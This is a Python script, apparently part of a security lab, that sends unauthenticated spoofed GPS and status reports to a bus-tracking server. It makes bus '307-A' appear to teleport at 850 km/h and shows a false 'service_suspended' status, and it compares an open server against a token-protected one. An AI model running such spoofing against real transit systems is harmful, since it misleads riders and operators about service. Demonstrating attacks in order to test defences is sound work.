#!/usr/bin/env python3
"""Attack 1 - GPS spoofing and fake status (unauthenticated outsider).

Scenario A (teleport): report an existing bus far outside Taipei at 850 km/h, so
the board shows it jumping across the map.
Scenario B (status):   report a false "service_suspended" status, so the board
shows a bogus out-of-service message.

Against the open server both succeed. Against the defended server both are
rejected at the authentication layer (no API token).

    python attacks/spoof.py --scenario both
"""

from __future__ import annotations

import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from _client import AttackClient, base_arg_parser, summarize_board  # noqa: E402

TARGET_BUS = "307-A"
# Kaohsiung-ish coordinates: ~300 km from Taipei, far outside the geofence.
FAR_LAT, FAR_LON = 22.6273, 120.3014


def run(server: str | None, scenario: str) -> None:
    atk = AttackClient(server, authenticated=False)
    try:
        print("[*] board before attack:")
        print(summarize_board(atk.board()))

        if scenario in ("teleport", "both"):
            payload = {
                "bus_id": TARGET_BUS,
                "lat": FAR_LAT,
                "lon": FAR_LON,
                "speed_kmh": 850.0,
                "status": "in_service",
                "timestamp": None,
            }
            r = atk.send(payload)
            print(f"\n[A] teleport spoof -> HTTP {r.status_code}  "
                  f"(bus {TARGET_BUS} jumped to {FAR_LAT},{FAR_LON} @ 850 km/h)")

        if scenario in ("status", "both"):
            payload = {
                "bus_id": TARGET_BUS,
                "lat": 25.0417,
                "lon": 121.5436,
                "speed_kmh": 0.0,
                "status": "service_suspended",
                "timestamp": None,
            }
            r = atk.send(payload)
            print(f"[B] status spoof   -> HTTP {r.status_code}  "
                  f"(bus {TARGET_BUS} forced to 'service_suspended')")

        time.sleep(0.3)
        print("\n[*] board after attack:")
        print(summarize_board(atk.board()))
    finally:
        atk.close()


def main() -> None:
    p = base_arg_parser(__doc__ or "GPS/status spoofing attack")
    p.add_argument("--scenario", choices=["teleport", "status", "both"], default="both")
    args = p.parse_args()
    run(args.server, args.scenario)


if __name__ == "__main__":
    main()
